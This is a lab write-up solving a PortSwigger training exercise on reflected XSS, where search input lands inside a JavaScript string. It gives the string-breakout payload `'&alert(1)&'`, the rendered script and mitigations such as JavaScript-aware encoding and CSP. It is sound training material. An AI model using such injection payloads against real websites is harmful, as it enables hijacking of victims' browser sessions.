# 🧩 09 Lab: Reflected XSS into a JavaScript String with Angle Brackets HTML-Encoded

> **Lab URL:** [PortSwigger Web Security Academy](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-angle-brackets-html-encoded)
> **Category:** Cross-site scripting (XSS)
> **Difficulty:** 🟢 Apprentice
> **Status:** ✅ Solved

---

## 📋 Lab Description

This lab reflects the `search` query parameter inside a **JavaScript string literal**, as part of an inline `<script>` block used to build a tracking pixel:

```html
<script>
    var searchTerms = '<REFLECTED INPUT>';
    document.write('<img src="/resources/images/tracker.gif?searchTerms=' + encodeURIComponent(searchTerms) + '">');
</script>
```

Angle brackets (`<` and `>`) in the input are HTML-encoded, so a classic `<script>` injection won't work. However, the input is reflected **unescaped inside a single-quoted JavaScript string**, and single quotes are not encoded at all. This means an attacker can close the string literal and inject arbitrary JavaScript directly into the existing `<script>` block, without needing any angle brackets.

To solve the lab, make the page execute `alert(document.domain)` (any `alert(1)`-style call is accepted by the lab).

> **Scope:** This walkthrough is for the intentionally vulnerable PortSwigger training lab only. Do not test these techniques against systems you do not own or have explicit authorization to test.

---

## 🔍 Reconnaissance

### Step 1: Submit a search and inspect the reflection point

With Burp Suite running, send a normal search request and look at the response:

```
GET /?search=Test HTTP/2
```

The response's inline script shows the `search` value reflected directly into a single-quoted JavaScript string, with no escaping of quotes:

```html
<script>
    var searchTerms = 'Test';
    document.write('<img src="/resources/images/tracker.gif?searchTerms=' + encodeURIComponent(searchTerms) + '">');
</script>
```

<img width="2559" height="1251" alt="Screenshot_2026-12-02_18_59_00" src="https://github.com/user-attachments/assets/c27a1320-7588-487b-898c-a21b71f5e701" />


---

## 🚀 Exploitation

### Step 2: Break out of the string without using angle brackets

Since quotes aren't encoded, the string can be closed early and new JavaScript injected directly, all without a single `<` or `>` character:

```
?search='&alert(1)&'
```

This makes the server render:

```html
var searchTerms = ''&alert(1)&'';
```

JavaScript evaluates this left to right: the first `&` forces the engine to evaluate `alert(1)` (popping the dialog) before converting both sides to numbers for the bitwise AND, after which the second `&` does the same again. The assignment itself never throws, so the rest of the script keeps running normally — this is what lets the payload execute cleanly without breaking the page.

<img width="2559" height="1251" alt="Screenshot_2026-12-02_19_00_05" src="https://github.com/user-attachments/assets/cec0b63b-f53d-4c19-bf77-26352ffc9d6d" />


### Step 3: Confirm the lab is solved

Reload the URL with the payload. The `alert(1)` dialog fires, and the lab banner flips to **Solved** with the message "Congratulations, you solved the lab!".

<img width="2559" height="1251" alt="Screenshot_2026-12-02_19_01_07" src="https://github.com/user-attachments/assets/098ee394-21ed-440a-99ff-8a55cfd67498" />
<img width="2559" height="1251" alt="Screenshot_2026-12-02_19_03_30" src="https://github.com/user-attachments/assets/d3fb1fbe-3145-4258-8e58-35df88884b71" />


---

## 🔄 Attack Flow Summary

| Step | Action | Expected result |
|---|---|---|
| 1 | Submit `?search=Test` and inspect the response in Burp | `search` is reflected unescaped inside a single-quoted JS string |
| 2 | Submit `?search='&alert(1)&'` | The string is closed and `alert(1)` is injected directly into the script |
| 3 | Load the crafted URL | `alert(1)` fires; lab marked as solved |

---

## 🧠 Key Takeaways

### 1. Root cause

The application correctly HTML-encodes angle brackets, preventing a new `<script>` tag from being injected. But it fails to account for the fact that user input is reflected **inside an existing script block**, where single quotes — not angle brackets — are the relevant special character. Context-aware encoding has to match the actual context the data lands in, not just the common HTML cases.

### 2. Impact

An attacker who can get a victim to open a crafted URL can execute arbitrary JavaScript in the victim's browser session — stealing cookies, performing actions as the victim, or redirecting them to a malicious page.

### 3. Mitigation strategies

| Defense | Recommendation |
|---|---|
| **Use JavaScript-aware output encoding** | When embedding data inside a `<script>` block, encode for the JavaScript string context (escaping quotes, backslashes, etc.), not just HTML entities. |
| **Avoid embedding user input in inline scripts** | Pass data to scripts via a safe channel (e.g. a `data-*` attribute read by JS, or `JSON.parse` of a properly-encoded JSON blob) instead of string-interpolating it directly into script source. |
| **Content Security Policy (CSP)** | A strict CSP (with no `unsafe-inline`) would prevent this injected script from executing even if the string breakout succeeded. |
| **Validate input where possible** | Restrict search terms to an expected character set when the use case allows it. |
| **Test every reflection context** | Treat each place user input is reflected (HTML body, attribute, JS string, URL, CSS) as its own encoding context during testing — one safe context doesn't imply another is safe. |

---

## 📚 References

- [PortSwigger — Cross-site scripting (XSS)](https://portswigger.net/web-security/cross-site-scripting)
- [PortSwigger — Reflected XSS into a JavaScript string with angle brackets HTML-encoded (lab)](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-angle-brackets-html-encoded)
- [OWASP — XSS Filter Evasion Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XSS_Filter_Evasion_Cheat_Sheet.html)

---

## 📸 Screenshots

All screenshots live in [`./screenshots`](./screenshots), in the order referenced above:

1. `01-burp-search-reflection-in-script.png` — Burp Repeater showing the search term reflected unescaped inside the inline script
2. `02-devtools-alert-fired.png` — DevTools showing the injected payload and the fired `alert(1)` dialog
3. `03-lab-solved-elements-panel.png` — the lab marked as solved, with the payload visible in the Elements panel

> 📝 **Author:** Hasan Abu Saber
> 📅 **Date solved:** 2026-12-06
